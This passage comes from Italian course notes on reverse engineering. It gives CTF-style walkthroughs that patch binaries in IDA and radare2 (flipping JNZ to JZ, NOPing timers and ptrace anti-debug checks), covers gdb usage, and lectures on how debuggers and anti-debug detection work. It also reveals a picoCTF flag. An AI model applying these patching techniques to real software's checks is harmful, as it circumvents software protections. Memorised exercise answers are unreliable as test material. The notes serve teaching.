Quello che possiamo fare, per esempio, è chiamare la funzione *give\_privileges* anche nel ramo else, giusto? Possiamo provare a fare questa cosa in IDA.

Ci interessa la seguente parte del codice, in cui è presente un test tra due registri (come nell'esercizio precedente) e, se è vero (password corretta), si chiama la funzione *print\_flag*.

![Image on page 138, not described yet](images/13e30a906a2c.webp)

Dal blocco principale, possiamo vedere che l'istruzione che salta è una *jnz*, ovvero "jump if not zero": se cambiamo il valore "*loc\_994*", che è l'etichetta della password sbagliata, con l'indirizzo del ramo True, l'esercizio è risolto.

Per prima cosa dobbiamo avere l'indirizzo del ramo True; possiamo cambiare la vista da "vista grafico/graph view" a "vista testo/text view" e si dovrebbe ottenere qualcosa di simile:

![Image on page 138, not described yet](images/44c3a9c70758.webp)

Da qui, comunque, possiamo vedere il codice in esadecimale con “Hex View”, come segue:

![Image on page 138, not described yet](images/1f6e85d1429c.webp)

Notiamo che “75 0C” grazie al link: http://ref.x86asm.net/coder64.html è l’istruzione JNZ (Jump if not Zero) in assembly e ha come opcode 75, mentre l’opposto JZ (Jump if Zero) ha opcode 74. Se cambiamo questo hex da 75 a 74, abbiamo risolto.

Ora possiamo provare a modificare il valore dell'istruzione jnz (986) e sostituire "loc\_9A0" con "0x998". Possiamo anche fare qualcosa di più intelligente, come sostituire l'istruzione *jnz* con il suo opposto *jz*. Procedete come segue:

1. Fate clic su 'jnz': ora dovrebbe essere evidenziato;

2. Andate su: Edit \> Patch program \> Assemble (e si modifica singolarmente la linea di assembly che 138 contiene jnz, cliccandola e premendo OK)

3. Scrivete "jz short loc\_994";

4. Premere OK.

In questo modo abbiamo modificato manualmente il flusso di esecuzione del nostro programma. Dobbiamo solo applicare questa patch al programma originale... e voilà!

Per applicare la patch al programma, procedere come segue:

1. Edit \> Patch program \> Apply patches to input file…

2. Confermare l'operazione

![Image on page 139, not described yet](images/17ba8884512f.webp)

Ciò è evidente comunque evidenziando cosa fa il codice:

![Image on page 139, not described yet](images/0bc21b186b69.webp)

1) BankAcc: Testo e Soluzione

Testo

*A code is sent to your OTP device to login in your bank account. Hope you didn't lose it!*

Qui, siccome come sempre non si specifica cosa fare, basta aprirsi il file direttamente in IDA e “fare cose”. Si noti che su Windows, per trovare questi eseguibili, occorre mettere “All known files” all’interno della finestra di selezione.

![Image on page 140, not described yet](images/c8a440ba4916.webp)

Soluzione

Ci viene chiesto di inserire un pin da inserire nel nostro conto bancario.

Possiamo vedere che ogni volta che il codice cambia, quindi non possiamo indovinare.

Apriamo quindi il binario con IDA.

Possiamo vedere che il flusso di esecuzione è molto semplice. Il programma utilizza funzioni casuali e *srand* per generare il codice; quindi, chiede di inserire il pin a 4 cifre, utilizza lo scanf per ottenere l'input dell'utente e controlla se corrispondono (cmp \[rbp-2Ch\], eax). Se non corrispondono dice che il PIN è sbagliato e mostra quello corretto, altrimenti stampa che il PIN è corretto, e poi vediamo che c'è una funzione di decrittografia e un *printf*, quindi probabilmente rivelerà la flag stampandola.

La patch qui è molto semplice, quello che dobbiamo fare è cambiare la condizione di salto: se i PIN sono uguali, andiamo al ramo sbagliato, altrimenti andiamo al ramo corretto. Invece del jnz (salto se non zero, il che significa se sono diversi) vogliamo jz (salto se zero, cioè se sono uguali).

Posizionandosi nel punto dell’istruzione “The pin is correct” e aprendo la “hex view”, vediamo che l'istruzione è 75 CD, dove 75 è l'opcode per JNZ. A questo punto:

- Possiamo sostituire questa con 74 CD, dove 74 è l’opcode per JZ (Jump if Zero), saltando sempre nel ramo giusto
- Possiamo sostituire 75 CD con 90 90, dove 90 è NOP

Applichiamo patch al binario utilizzando un editor esadecimale. Per prima cosa copiamo alcuni byte intorno all'istruzione per la patch (0x75 0xCD); per farlo, si fa tasto destro, si schiaccia “Edit”, dopodiché si modifica, si clicca “Apply Changes”. Successivamente, si clicca su Edit \> Patch program \> Apply patches on input file. Cambia 75 con 74 come abbiamo detto prima, o NOP con 90 90 invece di 75 5D e inserendo qualsiasi pin a 4 numeri, come prima, risolvo e trovo la flag:

![Image on page 140, not described yet](images/bc9c8990cfc2.webp)

2) Be Quick or Be Dead: Testo e Soluzione

Testo

*My machine is too slow for executing the program and reach the flag*

Soluzione

Eseguiamo il programma e troviamo qualcosa di simile a quanto descritto.

![Image on page 141, not described yet](images/ecdb2141e139.webp)

Apriamo il file con IDA.

![Image on page 141, not described yet](images/13b3e0e18b7c.webp)

Come si vede, il programma dispone di poche cose: di sicuro, a primo impatto siamo incuriositi dalle due funzioni *set\_timer* e *get\_key*, poi abbiamo *print\_flag*.

![Image on page 141, not described yet](images/15daddfa6c69.webp)

Questa funzione imposta un allarme su 1 secondo e quando va a 0 l'esecuzione del programma terminerà.

In particolare, imposta il tempo di allarme e ritorna la flag se fatta nel modo corretto, altrimenti stampa il messaggio d’errore visto sopra.

Passiamo per *get\_key*, che non fa anche ispezionata praticamente nulla, se non chiamare *calculate\_key*.

![Image on page 142, not described yet](images/a2ebdfe98562.webp)

![Image on page 142, not described yet](images/7f87833ce191.webp)

Il secondo blocco ricorre, mentre il primo carica i registri e il secondo li libera. Come si vede, addiziona 1 al contenuto proveniente da *rbp* e la variabile *var\_4*; questo, data la logica del programma che ha a che fare con un *time*, potrebbe far pensare di andare a modificare il file e una struttura ciclica, presumibilmente quella che fa scattare il timer.

Con le patch, vi sono varie possibilità; ad esempio, si può provare a sostituire *jnz* con *jz* nel loop.

![Image on page 142, not described yet](images/0d0dbbc2b495.webp)

Abbiamo raggiunto la flag.. ma è illeggibile. Forse abbiamo bisogno di raggiungere la chiave corretta per avere la flag .. ha senso, dal momento *che print\_flag* utilizza *decrypt\_flag* (sappiamo che gli algoritmi di crittografia / decrittografia devono utilizzare la chiave corretta).

L'idea alla base è che si debba, anche sulla base del nome dell’esercizio, non essere lenti; questo significa che possiamo andare ad intaccare la funzione *time* ed eseguire una NOP (quindi, inserendo una serie di 90) sul pezzo di codice che imposta il timer (*set\_timer*). In questo modo, arriveremo correttamente alla flag. Entrando nella Hex View:

![Image on page 142, not described yet](images/152fc677d6f9.webp)

Tasto destro Edit Inserisco 90 fino all’inizio della successiva call Apply changes, cioè:

![Image on page 142, not described yet](images/a1e5c708bb56.webp)

Il risultato sarà simile a:

![Image on page 143, not described yet](images/515b5b90fb95.webp)

Per applicare la patch al programma, procedere come segue:

1. Edit \> Patch program \> Apply patches to input file…

2. Confermare l'operazione

Su IDA View avremo questo:

![Image on page 143, not described yet](images/df3064177aa4.webp)

E su terminale avremo:

![Image on page 143, not described yet](images/6c47b76c024c.webp)

Soluzione alternativa 1

- Eseguire direttamente il programma con *gdb* e poi eseguire *run* stampa immediatamente la flag.

Soluzione alternativa 2

Usando *gdb-peda*:

- Eseguire il programma con *gdb be-quick-or-be-dead-1*
- Disassemblare il *main* con *disas main*
- Notare la presenza della funzione *set\_timer*; noi vorremmo non arrivare mai lì, settiamo un break

![Image on page 144, not described yet](images/d4bf6322de72.webp)

Impostato il break, saltiamo all’istruzione successiva e si ha la flag:

![Image on page 144, not described yet](images/5bfb065dff34.webp)

Soluzione alternativa 3

Con radare2:

- *aa*
- *afl*
- *VV @ sym.main*

![Image on page 144, not described yet](images/bc9821996ef0.webp)

- *VV @ sym.set\_timer* (setta il timer e setta l’allarme, che verrà attivato dopo un secondo e termina il programma):

![Image on page 145, not described yet](images/6f2baf3cabc4.webp)

Come fatto sopra, riempiamo di NOP la chiamata a *set\_timer*.

Possiamo farlo andando a prendere l’indirizzo della funzione, entrando in modalità scrittura (*oo+* il comando) e poi facendo la patch con *wa*.

![Image on page 145, not described yet](images/cff23842c6a3.webp)

Questo darà già la flag, ma la cosa è abbastanza lenta. Ispezionando la funzione *get\_key* che a sua volta chiama *calculate\_key*, andando come si vede a fare un loop da 0x72fe9111 a 0xe5fd2222 e restituisce 0xe5fd2222 come chiave.

![Image on page 146, not described yet](images/009b3571a4e6.webp)

Quindi, per risparmiare tempo, lo modifichiamo in modo da eseguire il ciclo da 0xe5fd2221 a 0xe5fd2222. Si noti che, affinché il comando wa funzioni, è necessario sostituire local\_4h con rbp-0x4 (la traduzione è visibile all'inizio della funzione).

![Image on page 146, not described yet](images/092b0a998841.webp)

3) Solitaire: Testo e Soluzione

*Let’s hack the solitaire!*

![Image on page 146, not described yet](images/a49b815e7542.webp)

*The goal of the challenge is to always have the same initial hand!*

*To install, open terminal in the folder and run*

Teoricamente, I comandi per far avviare l’esercizio dovrebbero essere i seguenti (scaricando la sola cartella dell’esercizio):

- *sudo apt-get install libncurses5-dev libncursesw5-dev* (necessario perchè *ttysolitaire* dipende da Ncurses)
- *sudo apt install gcc*
- *sudo apt install make*
- *make*
- *sudo make install*

In generale, per installarlo, potrebbe dare errori sulle dipendenze del file.

Seguire quindi eventualmente: https://github.com/mpereira/tty-solitaire

Soluzione che ho trovato io per farlo andare:

- *git clone https://github.com/mpereira/tty-solitaire.git*
- *cd tty-solitaire*
- *sudo make install*
- *ttysolitaire*

In IDA, poi, si andrà a provare a patchare il binario dato da questi comandi.

Comandi:

- Spazio per avere le carte dal mazzo
- Ci si sposta con le frecce, in particolare con le frecce su e giù per spostarsi tra le pile di carte - Quando si ha il puntatore in basso sulla pila di carte, si può scegliere la carta attuale con spazio - Per scegliere più carte sulla pila attuale, premere “m”
- Per scegliere meno carte sulla pila attuale, premere “n”

Soluzione

Aprendo il binario in IDA, vediamo un bel numero di funzioni. Ognuna di queste serve a inizializzare le carte, spostarle, mescolarle, riempirle, etc.

Dal momento che vogliamo che la mano iniziale sia sempre la stessa, potremmo cercare una chiamata a una funzione casuale che inizializza il mazzo. Aprendo il *main* con IDA, possiamo notare la stringa “you won”; forse ci interessa, eventualmente per saltarvi.

![Image on page 147, not described yet](images/7063f7ec23fa.webp)

Nello stesso blocco, esiste un *keyboard\_event* invocato, che associa tutte le mosse del gioco e fanno capire di chiamare altre funzioni; nello specifico, tutte quelle del gioco (che non dettagliamo). A questo punto, possiamo andare ad ispezionare, idealmente, la funzione che avvia le partite, quindi *game\_init* tra la lista delle funzioni.

![Image on page 148, not described yet](images/41be4ae1e60f.webp)

Possiamo notare tra tutte le chiamate spostamenti di carte, cursori, mazzi e varie cose. In particolare, salta all’occhio la funzione *shuffle\_deck*.

![Image on page 148, not described yet](images/de3e510a860a.webp)

Finalmente abbiamo trovato una chiamata \_*srand*, il che significa che chiama la funzione casuale per generare l'ordine delle carte nel mazzo. Prima di esso, vediamo una chiamata \_*time* e il risultato viene messo in *edi* prima della chiamata \_*srand*. Ciò significa fondamentalmente che utilizza la funzione \_*time* per generare il seme da alimentare nel random. Quindi, se rimuoviamo la chiamata a \_time e il *mov edi,eax*, in *edi* avremo sempre 0 (nota l'istruzione subito prima di chiamare \_*time*). Basta scrivere NOP su queste due istruzioni (*call \_time* e *mov edi, eax*), e il gioco è fatto.

Quindi, tra IDA View ed Hex View, avremo:

![Image on page 149, not described yet](images/8439fd6a2955.webp)

Patch di questo pezzo evidenziato in IDA che comprende entrambe le istruzioni:

![Image on page 149, not described yet](images/2b18e90cdcea.webp)

Applichiamo la patch come si vede qui:

![Image on page 149, not described yet](images/c37d6df47477.webp)

(quindi, vuol dire cliccare dove ci sono le due istruzioni call e mov, andare su “Hex View” e scrivere 90 su tutti i blocchi di byte word che comprendono le due istruzioni solo quelli).

Poi, si applica il risultato con

1. Edit \> Patch program \> Apply patches to input file…

2. Confermare l'operazione

Non esiste una flag qui, ma fare in modo di avere sempre la stessa mano iniziale. Così, giocando, funziona. Soluzione alternativa (trovata sul gruppo Telegram e riscritta/riadattata)

All’interno del main, vi è un "while" in attesa dell’evento da tastiera che controlla lo stato di vittoria; se inverti il salto vinci in automatico.

Come si vede sotto, si chiama la funzione per controllare se è stato vinto il gioco (game\_won), sotto c'è il salto che controlla cosa ha tornato la funzione e decide se loopare. Invertendolo, si vince in automatico. La call si trova dentro *game\_won*, come si vede qui:

![Image on page 149, not described yet](images/3142a73d96c5.webp)

Come si vede, la funzione salterebbe prima:

![Image on page 149, not described yet](images/d260e475aa1c.webp)

Quindi, basta invertire il salto (da JNZ a JZ come sempre) e si vince.

## Lezione 14: Debugging (Pier Paolo Tricomi)

Il debug è uno strumento forte che permette di ispezionare qualsiasi processo.

In origine:

- Per gli sviluppatori per risolvere i problemi
- Per gli aggressori per sfruttare le vulnerabilità

Conseguenze:

- Gli ingegneri della sicurezza hanno sviluppato tecniche per riconoscere se un processo è in fase di debug E possibilmente modificare il comportamento in base a ciò (questo è chiamato "anti-debug").

Per fare ciò, normalmente, si cerca di capire dove vengono assegnati i flag di sistema, dove vengono rilevati i punti di interruzione e gestite le eccezioni.

Viene suggerito un link che suggerisce come funzionano i debugger; fondamentalmente, usano una serie di funzioni Unix per controllare i processi e verificare come questi eseguono, a livello macchina, le istruzioni (per esempio tramite la funzione *ptrace()* con i breakpoint).

Di più al link: http://www.alexonlinux.com/how-debugger-works

Il *debugger* può essere un processo qualsiasi, normalmente tramite GDB (GNU Debugger), per cui creano (spawn) un nuovo processo o si attaccano ad un processo esistente. Il cosiddetto *debuggee* (processo a cui il debugger si attacca) e possono essere debuggate da *un solo processo*; il debugger, invece, può eseguire il debug su più processi. Il kernel (nucleo) gestisce l’interazione tra debugger e debuggee, tramite dei tools appositi (ptrace()).

![Image on page 150, not described yet](images/5b36d9e44ed2.webp)

*ptrace()* è una chiamata di sistema di Linux che consente a un processo (tracciatore/debugger) di ispezionare e controllare un altro processo (tracee/debuggee).

Quindi, il debugger usa *ptrace()* per controllare il debuggee, ad esempio, passo dopo passo, modificare le variabili, inserire punti di interruzione. Fonte: http://man7.org/linux/man-pages/man2/ptrace.2.html Firma:

```
-  long ptrace(enum __ptrace_request request, pid_t pid, void *addr, void *data);
```

Argomenti:

- *request*: tipo di "azione" che un debugger esegue su debuggee (ad esempio, leggere dalla memoria, scrivere nella memoria, ottenere/impostare il valore dei registri)
- *PID*: il processo a cui attaccarsi (può attaccarsi a sé stesso)
- *addr* e *data* sono utilizzati per trasferire i dati da/al debuggee

Ritorno:

- -1 se qualcosa non va, altrimenti dipende da *request*

Per lo spawn del processo debuggee:

- A seguito della fork() del processo

![Image on page 151, not described yet](images/f93ead7015b8.webp)

(crea zione in Unix) -

- Chiama la ptrace() per tracciare il processo (ptrace() si può anche attaccare ad un processo già spawnato) -
- GDB comincia a debuggare il programma -
- L’esecuzione porta allo spawn del file

ELF (binario) dell’esecuzione del programma

Per registrare il gestore dei segnali (signal handler):

- I registri GDB ricevono segnali

![Image on page 151, not described yet](images/40d7d2bd349c.webp)

appropriati dal kernel (attivati/triggerati dal debuggee) -

- Quando si avvia il debug, il signal handler manda una serie di segnali al kernel e, a sua volta, i registri hanno un loro handler dedicato (register handler). Questo per il processo *parent* (quindi, il programma di esecuzione), mentre il *child* è il processo eseguito e su cui agisce ptrace() -
- Il parent viene notificato dal kernel quando il programma in esecuzione incontra un breakpoint

Nota: *ptrace()* permette anche di collegarsi ad un processo già creato

Per le interazioni tra debugger e debuggee:

- Quando il debugger vuole inserire un

![Image on page 151, not described yet](images/9f8fefaf9f0b.webp)

breakpoint, sovrascrive il codice assembly con *int3 (OxCC)* e tiene traccia del valore precedente. Quando il debuggee esegue *0xCC*, il debugger viene notificato

- Prendiamo quindi il segnale, notificando GDB, poi seguiamo il flusso di esecuzione del programma (tracciato comunque da *ptrace()*), rimpiazzando CC (cioè, *0xCC* come scritto prima, ma in assembly intende “prima di 0xCC”) con la vecchia istruzione e continuiamo

Facendo un piccolo recap:

- il processo di debug è mediato dal kernel
- *ptrace()* è il “coltellino svizzero” per il debug dei processi
- Basta per la maggior parte del corso (nel contesto dei controlli anti-debug, non di altro; non aspettarsi cose utili dette da loro, suvvia)
- un debugger può eseguire il debug di più processi
- un debuggee può essere debuggato solo da un singolo debug
- i breakpoint non sono altro che istruzioni 0xCC iniettate nel processo di debuggee
- il debugger tiene traccia dei valori originali del debuggee
- *strace()* (strumento di debugging di GDB), GDB, ecc. si basano su *ptrace()* per funzionare

Ora, un'altra domanda utile: come fa un programma a capire che qualcuno sta eseguendo un debug su di esso?

Ci sono varie tecniche:

1) Controllare la funzione ptrace() (importante nelle challenge e comune). Per esempio, nel seguente codice, se PTRACE\_ME ritorna un errore, qualcuno sta già debuggando il programma. In questo modo, la funzione sta chiamando sé stessa ed è un controllo molto semplice.

![Image on page 153, not described yet](images/86660afe141b.webp)

2) Controllare le variabili di ambiente di GDB. Infatti, vengono subito localizzate nuove variabili di ambiente o quelle esistenti. Se esistono già in esecuzione variabili d’ambiente, GDB è già in esecuzione.

![Image on page 153, not described yet](images/6e75a7e5466c.webp)

3) Controllare le rilocazioni sullo heap di GDB. Alla fine della sezione *bss* (quindi, la sezione che contiene le variabili dichiarate ma non assegnate), lo heap di GDB viene spostato e riassegnato. 153 Quindi, la variabile si sposta/si gestisce in un altro punto

![Image on page 154, not described yet](images/d6197b7dd772.webp)

4) GDB no-ASLR (Address Space Layout Randomization). GDB alloca le librerie e il testo in indirizzi specifici (disabilitando ASLR) che possono essere riconosciuti (ad esempio l'indirizzo base delle librerie ELF e condivise). Se questi elementi si trovano in quegli indirizzi specifici, GDB viene rilevato. In particolare, le librerie sono caricate dinamicamente in indirizzi precisi e, grazie a questo, si possono sfruttare alcune vulnerabilità

5) Capire chi è il processo parent. In questo modo, è facile capire se il proprio parent è GDB, strace, o funzioni/processi (compreso il debugger stesso); basta controllare attentamente il codice

![Image on page 154, not described yet](images/9ceb21e409b3.webp)

6) "vDSO" (virtual dynamic shared object). Esso è una piccola libreria condivisa che il kernel mappa automaticamente nello spazio degli indirizzi di tutte le applicazioni dello spazio utente.

Controllando gli indirizzi di vDSO, sapendo che questo viene messo nello stack, si può rilevare il GDB.

![Image on page 154, not described yet](images/cfa0b3e62d09.webp)

Come bypassare l’anti-debug?

1) cercare l'implementazione di tecniche anti-debug:

- ad esempio, controllare ptrace(), 0xCC, getenv(), etc. (semplicemente, si può cambiare il punto in

```
cui la funzione salta, oppure controllare l’indirizzo chiamato dalla funzione);
```

- controllare anche i thread non *main*:
- le sezioni .init e .fini (e altre) possono contenere anche implementazioni di tecniche anti-debug (http://beefchunk.com/documentation/sysprogramming/binary\_formats/elf/elf\_from\_the\_programmers\_perspective/node3.html )

2) Utilizzare Hex Editor o Radare per applicare la patch (per togliere i controllo anti-debug)

Per quanto riguarda gli esercizi:

1) john galt is having some problems with his email again. But this time it's not his fault. Can you help him?

2) Using a debugging tool will be extremely useful on your missions. Can you run this program in gdb and find the flag?

3) The program detects if it is run into a debugger. Please remove the check

4) The program runs several checks to detect a debugging environment. If running into gdb, every test should FAIL. Patch the program to obtain PASS in every check even when running into GDB

## Esercizi Lezione 13

(si ricordi di rendere eseguibili i file binari o con tasto dx e mettendo tra le proprietà Eseguibile oppure con *chmod +x nomefile*)

1) Funmail: Testo e Soluzione

Testo *john galt is having some problems with his email again. But this time it's not his fault. Can you help him?* Viene fornito un file “funmail\_0” senza estensione, da aprire con IDA come al solito.

Attenzione *funmail2.0* è eseguibile a 32 bit. Su Ubuntu eseguire in ordine i successivi tre comandi: *sudo dpkg --add-architecture i386* *sudo apt-get update* *sudo apt-get install libc6:i386 libncurses5:i386 libstdc++6:i386*

Su Arch Linux, basta installare le librerie a 32-bit con *sudo pacman -S lib32-glibc*, impostare il file come eseguibile (questo descritto sopra) e poi scrivere *./funmail*

Soluzione

La descrizione dice:

*"John Galt sta avendo di nuovo alcuni problemi con la sua e-mail. Ma questa volta non è colpa sua. Puoi* *aiutarlo?"*

Sappiamo da un problema omonimo che *funmail* non memorizza la password in modo corretto. Possiamo provare a raggiungere la password come abbiamo fatto (*strings*).

![Image on page 156, not described yet](images/ade79ef76986.webp)

Vediamo subito qualcosa di sospetto, in particolare "more-secure-password" .

Per il resto, una serie di input che fanno ipoteticamente arrivare alla flag una volta acceduto quel punto (read email e seguenti).

![Image on page 156, not described yet](images/93b8ab4e929f.webp)

Abbiamo un messaggio di errore.

Sembra che ci siano alcuni problemi nel programma poiché inseriamo il nome utente e la password corretti. Apriamolo con IDA.

Controllando le varie funzioni, non possiamo fare moltissimo; semplicemente, stampa i messaggi di benvenuto (*printWelcome*), prende l’input (*getLine*), stampa l’e-mail (*printEmail*), chiamata quest’ultima dalla funzione *showEmails*.

Siamo interessati al terzo punto; tuttavia, come si può notare, l'errore del messaggio viene sempre visualizzato.

![Image on page 157, not described yet](images/64fb6a9a4378.webp)

Il problema è che qui il programma non chiama mai la funzione *showEmails,* infatti lancia solo un errore. Da dentro IDA, quindi, occorrerebbe far saltare il programma direttamente a quella funzione, stampando correttamente la flag.

Usiamo il debugger gdb per risolverlo. Quindi, si scrive *gdb funmail2.0.*

Eseguendo gdb, possiamo impostare un breakpoint (scrivendo *break main* oppure anche *b main*):

![Image on page 157, not described yet](images/49b63d89ddfd.webp)

Dopo aver scritto *run* (oppure *r*) dovremmo vedere diverse informazioni sull'esecuzione.

Ora possiamo fare quello che vogliamo, ad esempio chiamare *showEmails*, dato che vediamo dalle istruzioni precedenti che la sua chiamata rimane sullo stack.

![Image on page 157, not described yet](images/bc5116681e17.webp)

Possiamo semplicemente digitare in ordine: *b\* main – run - j\* showEmails*

Che restituisce quanto segue:

![Image on page 157, not described yet](images/dd98ab6a94fb.webp)

Alternativamente, si salta direttamente a *printFlag*: *b\* main – run - j\* printFlag* (permesso dall’esercizio) 2) Learn GDB: Testo e Soluzione

Testo

*Using a debugging tool will be extremely useful on your missions. Can you run this program in gdb and find* *the flag?*

Ci viene dato un file “run” senza estensione, assieme al testo dato.

Soluzione

L’esecuzione del file binario ci dà:

![Image on page 158, not described yet](images/b877bc652e62.webp)

Possiamo provare ad eseguire direttamente il programma con *gdb* e vedere cosa succede.

Notiamo, andando ad eseguire il programma con *gdb-peda* che la funzione main (comando *disas main*), chiama una funzione *decrypt\_flag*:

![Image on page 158, not described yet](images/7c439429bbb3.webp)

Aprendo il binario e studiandolo, possiamo vedere che c'è la funzione *decrypt\_flag*. Si nota con *disas* *decrypt\_flag* che la funzione non fa altro che chiamarsi ricorsivamente, se non per alcune funzioni come *putchar* (chiamandosi poi in automatico altre X volte ed eseguendo la stessa funzione appena descritta alla fine) e *strtol* (che converte ad intero).

Notiamo che i pezzi precedenti devono impostare *flag\_buf* che, come si vede dall’esecuzione, viene valorizzata tre volte con delle particolari stringhe, poi viene chiamato il carattere (la parte dopo esegue un controllo sullo stack per evitare smashing con *canary*, ndr per ora ma successivamente si).

Forse ci interessa piazzare un breakpoint prima dell’ultimo *putchar*. Questo perché è già stata eseguita la funzione di decriptazione della flag e la stringa potrebbe essere ancora in memoria. Nel qual caso, occorre piazzare un breakpoint all’indirizzo *0x00000000004008a8*, come si vede anche sotto:

![Image on page 159, not described yet](images/f1623f7ad663.webp)

Si utilizzi quindi il comando *b\* 0x00000000004008a8 – r* per individuare la flag:

![Image on page 159, not described yet](images/619bb96a7eed.webp)

In alternativa, è possibile utilizzare il comando *x/s flag\_buf* per visualizzare il contenuto della variabile.

```
Quindi, la bandiera è: picoCTF{gDb_iS_sUp3r_u53fuL_a6c61d82}
```

Ancora in alternativa, si noti che *flag\_buf* viene inserita dentro una variabile globale.

Quindi, eseguendo *disas decrypt\_flag* si può impostare un breakpoint alla fine, in particolare all’indirizzo dell’istruzione *leave*. Si possono notare vari caricamenti di registro nel punto *0x6013e8* \> *disas* *decrypt\_flag*

*Dump of assembler code for function decrypt\_flag:* *0x0000000000400786 \<+0\>: push rbp* *0x0000000000400787 \<+1\>: mov rbp,rsp* *0x000000000040078a \<+4\>: sub rsp,0x30* *0x000000000040078e \<+8\>: mov rax,QWORD PTR fs:0x28* *0x0000000000400797 \<+17\>: mov QWORD PTR \[rbp-0x8\],rax* *0x000000000040079b \<+21\>: xor eax,eax* *0x000000000040079d \<+23\>: mov edi,0x2f* *0x00000000004007a2 \<+28\>: call 0x400640 \<malloc@plt\>* *0x00000000004007a7 \<+33\>: mov QWORD PTR \[rip+0x200c3a\],rax \# 0x6013e8* *0x00000000004007ae \<+40\>: mov rax,QWORD PTR \[rip+0x200c33\] \# 0x6013e8* *0x00000000004007b5 \<+47\>: test rax,rax* *0x0000000000400854 \<+206\>: mov rdi,rax* *0x0000000000400857 \<+209\>: call 0x400630 \<strtol@plt\>* *0x000000000040085c \<+214\>: mov QWORD PTR \[rbp-0x18\],rax* *0x0000000000400860 \<+218\>: mov rdx,QWORD PTR \[rip+0x200b81\] \# 0x6013e8* *0x0000000000400867 \<+225\>: mov eax,DWORD PTR \[rbp-0x20\]* *0x000000000040086a \<+228\>: cdqe* *--skipped lots of lines--* *0x0000000000400890 \<+266\>: jle 0x4007ec \<decrypt\_flag+102\>* *0x0000000000400896 \<+272\>: mov rdx,QWORD PTR \[rip+0x200b4b\] \# 0x6013e8* *0x000000000040089d \<+279\>: mov eax,DWORD PTR \[rbp-0x20\]* *0x00000000004008a0 \<+282\>: cdqe* *0x00000000004008a2 \<+284\>: add rax,rdx* *0x00000000004008a5 \<+287\>: mov BYTE PTR \[rax\],0x0* *0x00000000004008a8 \<+290\>: mov edi,0xa* *0x00000000004008ad \<+295\>: call 0x4005f0 \<putchar@plt\>* *0x00000000004008b2 \<+300\>: nop* *0x00000000004008b3 \<+301\>: mov rax,QWORD PTR \[rbp-0x8\]* *0x00000000004008b7 \<+305\>: xor rax,QWORD PTR fs:0x28* *0x00000000004008c0 \<+314\>: je 0x4008c7 \<decrypt\_flag+321\>* *0x00000000004008c2 \<+316\>: call 0x400610 \<\_\_stack\_chk\_fail@plt\>* *--\>0x00000000004008c7 \<+321\>: leave* *0x00000000004008c8 \<+322\>: ret*

*End of assembler dump.*

Come comandi in successione (con *x/s* che fa vedere il contenuto come stringa della variabile) *b\* 0x00000000004008c7 – r – x/s \*0x6013e8*

In questo modo, la flag viene rivelata:

![Image on page 160, not described yet](images/fd481a3c9b23.webp)

3) Don’t debug me please: Testo e Soluzione

Testo

*The program detects if it is run into a debugger. Please remove the check!*

Ci viene dato un file “*dontdebugmeplease*” senza estensione, assieme al testo dato.

Soluzione

Provando ad eseguirlo direttamente, rimane ad eseguire senza andare avanti; basterà inserire un qualsiasi input e il programma dirà *nope*.

Controllando con checksec, vediamo che il file si protegge da scritture dello stack, ROP/GOT/shellcode/BO.

![Image on page 161, not described yet](images/358ff17ca848.webp)

Proviamo quindi immediatamente a passarlo per le armi di *gdb*.

Eseguendo *gdb dontdebugmeplease* e disassemblando il main, possiamo vedere che viene utilizzata una *fgets* per leggere un file, una *strlen*, varie *puts* e pure le *strcmp*.

A una prima occhiata, nulla di interessante.

Il nome stesso dell’esercizio suggerisce che è in atto una tecnica anti-debug. Dal *main* come detto, non appare nulla di utile. Diamo un occhio a *\_start*, vero punto di caricamento del programma. La teoria “dovrebbe” averci suggerito di dare un’occhiata alle funzioni precedenti al caricamento del *main*, nello specifico alla funzione *init*. Si può notare che contiene il controllo anti-debug con la funzione *ptrace*.

![Image on page 161, not described yet](images/fc92fb3ebdbf.webp)

Per evitare l’esecuzione di *ptrace*, possiamo cliccare *call \_ptrace* e poi successivamente riempire di NOP (quindi 90) l’esadecimale, andando nella Hex View e modificando questi byte:

![Image on page 161, not described yet](images/f97982cb9d6a.webp)

Dopo la patch, possiamo usare *gdb* per recuperare la nostra bandiera.

Questo non cambia nulla a livello di esecuzione del programma, purtroppo.

Torniamo a disassemblare il main (con *gdb dontdebugmeplease – b\* main – r – disassemble/disas*). Possiamo vedere che chiama *fgets* per ottenere l'input dell'utente e quindi utilizza *strlen* per confrontare la 161 lunghezza dell'input con 7 (si ha infatti *strlen* e *cmp rax, 0x7*). Se sopra i 7 caratteri, continua i controlli, altrimenti finisce.

Quindi, sappiamo che l'input deve essere più lungo di 7. Si utilizza uno *strcmp* per controllare due stringhe, l'input dell'utente di nuovo e un'altra stringa, si spera la nostra flag (si ha infatti *test eax, eax*).

![Image on page 162, not described yet](images/44bce942cc7e.webp)

Attenzione: ad una prima esecuzione del programma, eseguendo *disas main*, gli indirizzi sono del tipo *0x0000000000* e sono uguali a questi; per poter fare questi salti occorre eseguirlo, piazzare il breakpoint sul main e poi disassemblare la funzione in esecuzione. Allora gli indirizzi diventano tutti del tipo *0x0000555555*.

Si noti che, controllando la sicurezza del file con "checksec", vi è la rilocazione degli indirizzi attivata (PIE Enabled). Questo significa che prima di eseguire il file ed eseguire "disas" comporta avere gli indirizzi con prefisso 0x0000, mentre mettere il break sul main, eseguire e poi fare "disas" comporta l'avere prefisso "modificato".

Mettiamo quindi un breakpoint prima dello *strcmp*, quindi all’indirizzo *0x00005555554008d3*

Eseguiamo quindi il programma mettendo un input di almeno 7 caratteri (*b\* 0x00005555554008d3 – r –* *info registers* per vedere il contenuto delle variabili dopo l’esecuzione).

In particolare, diamo un’occhiata ai registri che vedevamo contenere variabili/memorizzazioni di valori, etc. L’unica cosa che possiamo fare in questo programma, date le contromisure di cui sopra, è proprio questa.

Si può dare un’occhiata, per esempio, ad uno dei registri come *rdi/rsi,* etc.

Il comando *info registers* (oppure *i r* quando abbreviato) dà come output:

![Image on page 163, not described yet](images/9e6d87e7a21a.webp)

Per esempio, prendendo *rsi*, avremo effettivamente la flag (visibile, come per altri casi, facendo *strings* *nomefile*):

![Image on page 163, not described yet](images/cbc6aff7f94c.webp)

Pro tip: Aprire il file con Ghidra permette di vedere la flag subito, infatti ci sta uno *strcmp* con la flag nel main disassemblato.

4) Debug me not: Testo e soluzione

Testo

*The program runs several checks to detect a debugging environment. If running into gdb, every test should* *FAIL. Patch the program to obtain PASS in every check even when running into gdb*

